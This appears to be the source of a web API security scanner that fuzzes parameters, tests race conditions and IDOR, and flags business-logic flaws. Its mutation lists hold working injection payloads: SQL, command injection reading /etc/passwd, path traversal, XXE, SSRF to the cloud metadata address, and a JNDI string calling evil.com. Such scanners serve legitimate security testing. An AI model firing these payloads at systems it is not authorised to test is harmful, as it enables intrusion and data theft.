import asyncio
import hashlib
import time
from collections.abc import Callable
from dataclasses import dataclass, field
from enum import Enum
from typing import Any

import httpx
from rich.console import Console

console = Console()


class ParamType(Enum):
    INTEGER = "integer"
    FLOAT = "float"
    STRING = "string"
    BOOLEAN = "boolean"
    ARRAY = "array"
    OBJECT = "object"
    FILE = "file"


class MutationStrategy(Enum):
    BOUNDARY = "boundary"
    TYPE_CONFUSION = "type_confusion"
    NEGATIVE = "negative"
    OVERSIZED = "oversized"
    EMPTY = "empty"
    SPECIAL_CHARS = "special_chars"
    NULL_BYTE = "null_byte"
    UNICODE = "unicode"
    SQL_INJECTION = "sql_injection"
    NOSQL_INJECTION = "nosql_injection"
    COMMAND_INJECTION = "command_injection"
    PATH_TRAVERSAL = "path_traversal"
    XXE = "xxe"
    SSRF = "ssrf"


@dataclass
class Parameter:
    name: str
    param_type: ParamType
    required: bool = False
    default: Any = None
    enum_values: list[Any] | None = None
    min_value: float | None = None
    max_value: float | None = None
    pattern: str | None = None
    format: str | None = None
    location: str = "query"
    description: str = ""


@dataclass
class Endpoint:
    path: str
    method: str
    parameters: list[Parameter]
    auth_required: bool = False
    roles: list[str] = field(default_factory=list)
    description: str = ""
    responses: dict[int, dict] = field(default_factory=dict)


@dataclass
class MutationResult:
    parameter: str
    original_value: Any
    mutated_value: Any
    strategy: MutationStrategy
    response_status: int | None = None
    response_body: str | None = None
    response_time: float | None = None
    error: str | None = None
    evidence: dict = field(default_factory=dict)


@dataclass
class RaceConditionResult:
    endpoint: str
    method: str
    concurrent_requests: int
    responses: list[dict]
    state_changes: list[dict]
    vulnerability_found: bool = False
    evidence: dict = field(default_factory=dict)


@dataclass
class IDORResult:
    endpoint: str
    parameter: str
    original_value: str
    tested_value: str
    accessible: bool
    response_status: int
    response_body: str | None = None
    evidence: dict = field(default_factory=dict)
    error: str | None = None


@dataclass
class PatternMatch:
    pattern_name: str
    endpoint: str
    parameter: str
    description: str
    severity: str
    evidence: dict = field(default_factory=dict)


@dataclass
class BusinessLogicResult:
    scan_id: str
    target_url: str
    endpoints_tested: int
    mutations: list[MutationResult] = field(default_factory=list)
    race_conditions: list[RaceConditionResult] = field(default_factory=list)
    idor_findings: list[IDORResult] = field(default_factory=list)
    pattern_matches: list[PatternMatch] = field(default_factory=list)
    summary: dict = field(default_factory=dict)
    timestamp: float = field(default_factory=time.time)


class ParamPermuter:
    def __init__(self, max_mutations_per_param: int = 50):
        self.max_mutations_per_param = max_mutations_per_param
        self.mutation_strategies = {
            ParamType.INTEGER: [
                MutationStrategy.BOUNDARY,
                MutationStrategy.NEGATIVE,
                MutationStrategy.OVERSIZED,
                MutationStrategy.EMPTY,
                MutationStrategy.TYPE_CONFUSION,
            ],
            ParamType.FLOAT: [
                MutationStrategy.BOUNDARY,
                MutationStrategy.NEGATIVE,
                MutationStrategy.OVERSIZED,
                MutationStrategy.TYPE_CONFUSION,
            ],
            ParamType.STRING: [
                MutationStrategy.BOUNDARY,
                MutationStrategy.EMPTY,
                MutationStrategy.SPECIAL_CHARS,
                MutationStrategy.NULL_BYTE,
                MutationStrategy.UNICODE,
                MutationStrategy.SQL_INJECTION,
                MutationStrategy.NOSQL_INJECTION,
                MutationStrategy.COMMAND_INJECTION,
                MutationStrategy.PATH_TRAVERSAL,
                MutationStrategy.XXE,
                MutationStrategy.SSRF,
            ],
            ParamType.BOOLEAN: [
                MutationStrategy.TYPE_CONFUSION,
                MutationStrategy.EMPTY,
            ],
            ParamType.ARRAY: [
                MutationStrategy.EMPTY,
                MutationStrategy.OVERSIZED,
                MutationStrategy.TYPE_CONFUSION,
            ],
            ParamType.OBJECT: [
                MutationStrategy.EMPTY,
                MutationStrategy.TYPE_CONFUSION,
            ],
            ParamType.FILE: [
                MutationStrategy.OVERSIZED,
                MutationStrategy.PATH_TRAVERSAL,
            ],
        }

    def generate_mutations(self, param: Parameter, original_value: Any) -> list[MutationResult]:
        strategies = self.mutation_strategies.get(param.param_type, [])
        mutations = []

        for strategy in strategies:
            mutated_values = self._apply_strategy(param, original_value, strategy)
            for mutated in mutated_values[:self.max_mutations_per_param]:
                mutations.append(MutationResult(
                    parameter=param.name,
                    original_value=original_value,
                    mutated_value=mutated,
                    strategy=strategy,
                ))

        return mutations

    def _apply_strategy(self, param: Parameter, value: Any, strategy: MutationStrategy) -> list[Any]:
        results: list[Any] = []

        if strategy == MutationStrategy.BOUNDARY:
            if param.param_type in (ParamType.INTEGER, ParamType.FLOAT):
                if param.min_value is not None:
                    results.append(param.min_value - 1)
                    results.append(param.min_value)
                    results.append(param.min_value + 1)
                if param.max_value is not None:
                    results.append(param.max_value - 1)
                    results.append(param.max_value)
                    results.append(param.max_value + 1)
                results.extend([0, -1, 1, 2**31 - 1, 2**31, 2**63 - 1, 2**63])

        elif strategy == MutationStrategy.NEGATIVE:
            if param.param_type in (ParamType.INTEGER, ParamType.FLOAT):
                results.extend([-1, -100, -999999, -2**31, -2**63])

        elif strategy == MutationStrategy.OVERSIZED:
            if param.param_type == ParamType.INTEGER:
                results.extend([2**31, 2**32, 2**63, 2**64, 10**100])
            elif param.param_type == ParamType.FLOAT:
                results.extend([1e100, 1e308, float('inf'), float('-inf'), float('nan')])
            elif param.param_type == ParamType.STRING:
                results.extend(["A" * 1000, "A" * 10000, "A" * 100000])
            elif param.param_type == ParamType.ARRAY:
                results.extend([list(range(1000)), list(range(10000))])

        elif strategy == MutationStrategy.EMPTY:
            results.extend([None, "", [], {}, 0, False])

        elif strategy == MutationStrategy.SPECIAL_CHARS:
            results.extend([
                "<script>alert(1)</script>",
                "' OR '1'='1",
                "'; DROP TABLE users; --",
                "../../etc/passwd",
                "${jndi:ldap://evil.com}",
                "{{7*7}}",
                "<%= 7*7 %>",
                "`id`",
                "$(id)",
                "|id",
                ";id",
                "\x00",
                "\n\r\t",
                "🚀💣🔥",
                "𝔸𝕓𝕔",  # noqa: RUF001 — intentional unicode fuzz corpus
            ])

        elif strategy == MutationStrategy.NULL_BYTE:
            results.extend(["test\x00", "test\x00.jpg", "admin\x00"])

        elif strategy == MutationStrategy.UNICODE:
            results.extend([
                "тест",
                "测试",
                "テスト",
                "🎉",
                "𝔸𝕓𝕔𝕕",  # noqa: RUF001 — intentional unicode fuzz corpus
                "\u202e\u202d",
                "\ufeff",
            ])

        elif strategy == MutationStrategy.SQL_INJECTION:
            results.extend([
                "' OR '1'='1",
                "' UNION SELECT NULL--",
                "'; WAITFOR DELAY '0:0:5'--",
                "1' OR '1'='1' --",
                "admin'--",
                "' OR 1=1#",
            ])

        elif strategy == MutationStrategy.NOSQL_INJECTION:
            results.extend([
                '{"$ne": null}',
                '{"$gt": ""}',
                '{"$regex": ".*"}',
                '{"$where": "1==1"}',
            ])

        elif strategy == MutationStrategy.COMMAND_INJECTION:
            results.extend([
                "; cat /etc/passwd",
                "| cat /etc/passwd",
                "`cat /etc/passwd`",
                "$(cat /etc/passwd)",
                "&& cat /etc/passwd",
                "; sleep 5",
            ])

        elif strategy == MutationStrategy.PATH_TRAVERSAL:
            results.extend([
                "../../etc/passwd",
                "..\\..\\windows\\system32\\drivers\\etc\\hosts",
                "/etc/passwd",
                "C:\\Windows\\System32\\drivers\\etc\\hosts",
                "....//....//etc/passwd",
                "..%2f..%2fetc%2fpasswd",
            ])

        elif strategy == MutationStrategy.XXE:
            results.extend([
                '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                '<!DOCTYPE test [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]>',
            ])

        elif strategy == MutationStrategy.SSRF:
            results.extend([
                "http://169.254.169.254/latest/meta-data/",
                "http://localhost:8080/admin",
                "http://127.0.0.1:22",
                "file:///etc/passwd",
                "gopher://127.0.0.1:6379/_*1%0d%0a",
            ])

        elif strategy == MutationStrategy.TYPE_CONFUSION:
            if param.param_type == ParamType.STRING:
                results.extend([123, True, "[]", "{}", "null"])
            elif param.param_type == ParamType.INTEGER:
                results.extend(["123", "abc", "true", "[]", "{}"])
            elif param.param_type == ParamType.BOOLEAN:
                results.extend(["true", "false", "1", "0", "[]", "{}"])
            elif param.param_type == ParamType.ARRAY:
                results.extend(["not-array", "123", "{}", "true"])
            elif param.param_type == ParamType.OBJECT:
                results.extend(["not-object", "123", "[]", "true"])

        # Deduplicate while preserving order and handling unhashable types
        seen: set[Any] = set()
        unique: list[Any] = []
        for item in results:
            try:
                if item not in seen:
                    seen.add(item)
                    unique.append(item)
            except TypeError:
                # Unhashable type (list, dict) - use string representation
                key = str(item)
                if key not in seen:
                    seen.add(key)
                    unique.append(item)
        return unique[:self.max_mutations_per_param]


class RaceConditionTester:
    def __init__(self, max_concurrent: int = 10, timeout: float = 30.0):
        self.max_concurrent = max_concurrent
        self.timeout = timeout

    async def test_endpoint(self, client: httpx.AsyncClient, endpoint: Endpoint,
                            base_params: dict, num_requests: int = 10) -> RaceConditionResult:
        barrier = asyncio.Barrier(num_requests) if hasattr(asyncio, "Barrier") else None
        release_at: list[float] = []

        async def make_request(request_id: int):
            if barrier is not None:
                await barrier.wait()
            release_at.append(time.perf_counter())
            params = base_params.copy()
            params["_race_id"] = request_id
            start = time.perf_counter()
            try:
                if endpoint.method.upper() == "GET":
                    resp = await client.get(endpoint.path, params=params, timeout=self.timeout)
                elif endpoint.method.upper() == "POST":
                    resp = await client.post(endpoint.path, json=params, timeout=self.timeout)
                else:
                    resp = await client.request(endpoint.method, endpoint.path, json=params, timeout=self.timeout)
                return {
                    "request_id": request_id,
                    "status": resp.status_code,
                    "body": resp.text[:1000],
                    "headers": dict(resp.headers),
                    "time": time.perf_counter() - start,
                }
            except Exception as e:
                return {
                    "request_id": request_id,
                    "error": str(e),
                    "time": time.perf_counter() - start,
                }

        tasks = [make_request(i) for i in range(num_requests)]
        responses = await asyncio.gather(*tasks, return_exceptions=True)

        valid_responses = [r for r in responses if isinstance(r, dict)]
        burst_window_ms = ((max(release_at) - min(release_at)) * 1000.0
                           if len(release_at) > 1 else 0.0)

        state_changes = self._detect_state_changes(valid_responses)
        vulnerability_found = len(state_changes) > 0

        return RaceConditionResult(
            endpoint=endpoint.path,
            method=endpoint.method,
            concurrent_requests=num_requests,
            responses=valid_responses,
            state_changes=state_changes,
            vulnerability_found=vulnerability_found,
            evidence={"total_requests": num_requests,
                      "successful": len(valid_responses),
                      "burst_window_ms": round(burst_window_ms, 3),
                      "synchronized": barrier is not None},
        )

    def _detect_state_changes(self, responses: list[dict]) -> list[dict]:
        changes: list[dict[str, Any]] = []
        status_codes = [r.get("status") for r in responses if "status" in r]
        bodies = [r.get("body") for r in responses if "body" in r]

        if len(set(status_codes)) > 1:
            changes.append({
                "type": "status_code_inconsistency",
                "values": status_codes,
            })

        if len(set(bodies)) > 1:
            changes.append({
                "type": "response_body_inconsistency",
                "unique_bodies": len(set(bodies)),
            })

        return changes


class IDORFinder:
    def __init__(self, client: httpx.AsyncClient):
        self.client = client

    async def test_idor(self, endpoint: Endpoint, param_name: str,
                       original_value: str, test_values: list[str]) -> list[IDORResult]:
        results = []

        for test_value in test_values:
            params = {param_name: test_value}
            try:
                if endpoint.method.upper() == "GET":
                    resp = await self.client.get(endpoint.path, params=params)
                else:
                    resp = await self.client.post(endpoint.path, json=params)

                accessible = resp.status_code == 200
                results.append(IDORResult(
                    endpoint=endpoint.path,
                    parameter=param_name,
                    original_value=original_value,
                    tested_value=test_value,
                    accessible=accessible,
                    response_status=resp.status_code,
                    response_body=resp.text[:2000] if accessible else None,
                    evidence={"test_value": test_value},
                ))
            except Exception as e:
                results.append(IDORResult(
                    endpoint=endpoint.path,
                    parameter=param_name,
                    original_value=original_value,
                    tested_value=test_value,
                    accessible=False,
                    response_status=0,
                    error=str(e),
                ))

        return results


class LogicPatternLibrary:
    def __init__(self):
        self.patterns = PATTERN_LIBRARY

    def match(self, endpoint: Endpoint, param: Parameter, response: httpx.Response) -> list[PatternMatch]:
        matches = []
        for pattern in self.patterns:
            if pattern.matches(endpoint, param, response):
                matches.append(PatternMatch(
                    pattern_name=pattern.name,
                    endpoint=endpoint.path,
                    parameter=param.name,
                    description=pattern.description,
                    severity=pattern.severity,
                    evidence={"pattern": pattern.name},
                ))
        return matches


@dataclass
class Pattern:
    name: str
    description: str
    severity: str
    param_types: list[ParamType]
    locations: list[str]
    check_fn: Callable[..., bool]

    def matches(self, endpoint: Endpoint, param: Parameter, response: httpx.Response) -> bool:
        if param.param_type not in self.param_types:
            return False
        if param.location not in self.locations:
            return False
        return self.check_fn(endpoint, param, response)


def _check_negative_quantity(endpoint: Endpoint, param: Parameter, response: httpx.Response) -> bool:
    if param.param_type == ParamType.INTEGER and param.name.lower() in ("quantity", "amount", "count", "qty"):
        return response.status_code == 200
    return False


def _check_price_manipulation(endpoint: Endpoint, param: Parameter, response: httpx.Response) -> bool:
    if param.param_type in (ParamType.INTEGER, ParamType.FLOAT) and param.name.lower() in ("price", "cost", "amount", "total"):
        return response.status_code == 200
    return False


def _check_coupon_reuse(endpoint: Endpoint, param: Parameter, response: httpx.Response) -> bool:
    if "coupon" in param.name.lower() or "promo" in param.name.lower() or "discount" in param.name.lower():
        return response.status_code == 200
    return False


def _check_workflow_bypass(endpoint: Endpoint, param: Parameter, response: httpx.Response) -> bool:
    if param.name.lower() in ("step", "stage", "status", "state", "workflow"):
        return response.status_code == 200
    return False


def _check_idor_pattern(endpoint: Endpoint, param: Parameter, response: httpx.Response) -> bool:
    if param.name.lower() in ("id", "user_id", "account_id", "order_id", "item_id") and param.param_type == ParamType.INTEGER:
        return response.status_code == 200
    return False


def _check_mass_assignment(endpoint: Endpoint, param: Parameter, response: httpx.Response) -> bool:
    if param.location == "body" and param.param_type == ParamType.OBJECT:
        return response.status_code == 200
    return False


def _check_rate_limit_bypass(endpoint: Endpoint, param: Parameter, response: httpx.Response) -> bool:
    return response.status_code == 200 and "x-ratelimit" in str(response.headers).lower()


PATTERN_LIBRARY = [
    Pattern(
        name="negative_quantity",
        description="Negative quantity accepted in order/cart",
        severity="high",
        param_types=[ParamType.INTEGER],
        locations=["query", "body"],
        check_fn=_check_negative_quantity,
    ),
    Pattern(
        name="price_manipulation",
        description="Price/cost parameter manipulation possible",
        severity="critical",
        param_types=[ParamType.INTEGER, ParamType.FLOAT],
        locations=["query", "body"],
        check_fn=_check_price_manipulation,
    ),
    Pattern(
        name="coupon_reuse",
        description="Coupon/promo code reuse or bypass",
        severity="high",
        param_types=[ParamType.STRING],
        locations=["query", "body", "header"],
        check_fn=_check_coupon_reuse,
    ),
    Pattern(
        name="workflow_bypass",
        description="Workflow/state step bypass",
        severity="high",
        param_types=[ParamType.STRING, ParamType.INTEGER],
        locations=["query", "body"],
        check_fn=_check_workflow_bypass,
    ),
    Pattern(
        name="idor_pattern",
        description="Direct object reference exposure",
        severity="high",
        param_types=[ParamType.INTEGER, ParamType.STRING],
        locations=["query", "path", "body"],
        check_fn=_check_idor_pattern,
    ),
    Pattern(
        name="mass_assignment",
        description="Mass assignment via object parameter",
        severity="critical",
        param_types=[ParamType.OBJECT],
        locations=["body"],
        check_fn=_check_mass_assignment,
    ),
    Pattern(
        name="rate_limit_bypass",
        description="Rate limit bypass detected",
        severity="medium",
        param_types=[ParamType.STRING, ParamType.INTEGER],
        locations=["query", "header"],
        check_fn=_check_rate_limit_bypass,
    ),
]


class BusinessLogicEngine:
    def __init__(self, base_url: str, auth_headers: dict | None = None,
                 max_concurrent: int = 10, timeout: float = 30.0):
        self.base_url = base_url.rstrip("/")
        self.auth_headers = auth_headers or {}
        self.max_concurrent = max_concurrent
        self.timeout = timeout
        self.param_permuter = ParamPermuter()
        self.race_tester = RaceConditionTester(max_concurrent, timeout)
        self.pattern_library = LogicPatternLibrary()
        self.client: httpx.AsyncClient | None = None
        self.idor_finder: IDORFinder | None = None

    async def start(self):
        self.client = httpx.AsyncClient(
            base_url=self.base_url,
            headers=self.auth_headers,
            timeout=self.timeout,
            follow_redirects=True,
        )
        self.idor_finder = IDORFinder(self.client)

    async def stop(self):
        if self.client:
            await self.client.aclose()

    async def scan_endpoints(self, endpoints: list[Endpoint],
                            base_params: dict | None = None) -> BusinessLogicResult:
        scan_id = hashlib.md5(f"{self.base_url}{time.time()}".encode()).hexdigest()[:12]
        result = BusinessLogicResult(
            scan_id=scan_id,
            target_url=self.base_url,
            endpoints_tested=len(endpoints),
        )

        base_params = base_params or {}

        for endpoint in endpoints:
            await self._test_endpoint(endpoint, base_params, result)

        result.summary = self._generate_summary(result)
        return result

    async def _test_endpoint(self, endpoint: Endpoint, base_params: dict, result: BusinessLogicResult):
        for param in endpoint.parameters:
            original_value = base_params.get(param.name, param.default)
            if original_value is None:
                original_value = self._get_default_value(param)

            mutations = self.param_permuter.generate_mutations(param, original_value)

            for mutation in mutations:
                await self._execute_mutation(endpoint, param, mutation, base_params, result)

        if endpoint.method.upper() in ("POST", "PUT", "PATCH"):
            assert self.client is not None
            race_result = await self.race_tester.test_endpoint(
                self.client, endpoint, base_params
            )
            result.race_conditions.append(race_result)

    async def _execute_mutation(self, endpoint: Endpoint, param: Parameter,
                               mutation: MutationResult, base_params: dict, result: BusinessLogicResult):
        params = base_params.copy()
        params[param.name] = mutation.mutated_value

        start = time.time()
        try:
            assert self.client is not None
            if endpoint.method.upper() == "GET":
                resp = await self.client.get(endpoint.path, params=params)
            else:
                resp = await self.client.request(endpoint.method, endpoint.path, json=params)

            mutation.response_status = resp.status_code
            mutation.response_body = resp.text[:2000]
            mutation.response_time = time.time() - start

            pattern_matches = self.pattern_library.match(endpoint, param, resp)
            result.pattern_matches.extend(pattern_matches)

        except Exception as e:
            mutation.error = str(e)
            mutation.response_time = time.time() - start

        result.mutations.append(mutation)

    def _get_default_value(self, param: Parameter) -> Any:
        defaults = {
            ParamType.INTEGER: 1,
            ParamType.FLOAT: 1.0,
            ParamType.STRING: "test",
            ParamType.BOOLEAN: True,
            ParamType.ARRAY: [],
            ParamType.OBJECT: {},
        }
        return defaults.get(param.param_type, "test")

    def _generate_summary(self, result: BusinessLogicResult) -> dict:
        return {
            "total_mutations": len(result.mutations),
            "successful_mutations": sum(1 for m in result.mutations if m.response_status == 200),
            "error_mutations": sum(1 for m in result.mutations if m.error),
            "race_conditions_tested": len(result.race_conditions),
            "race_vulnerabilities": sum(1 for r in result.race_conditions if r.vulnerability_found),
            "idor_findings": len(result.idor_findings),
            "pattern_matches": len(result.pattern_matches),
            "critical_patterns": sum(1 for p in result.pattern_matches if p.severity == "critical"),
            "high_patterns": sum(1 for p in result.pattern_matches if p.severity == "high"),
        }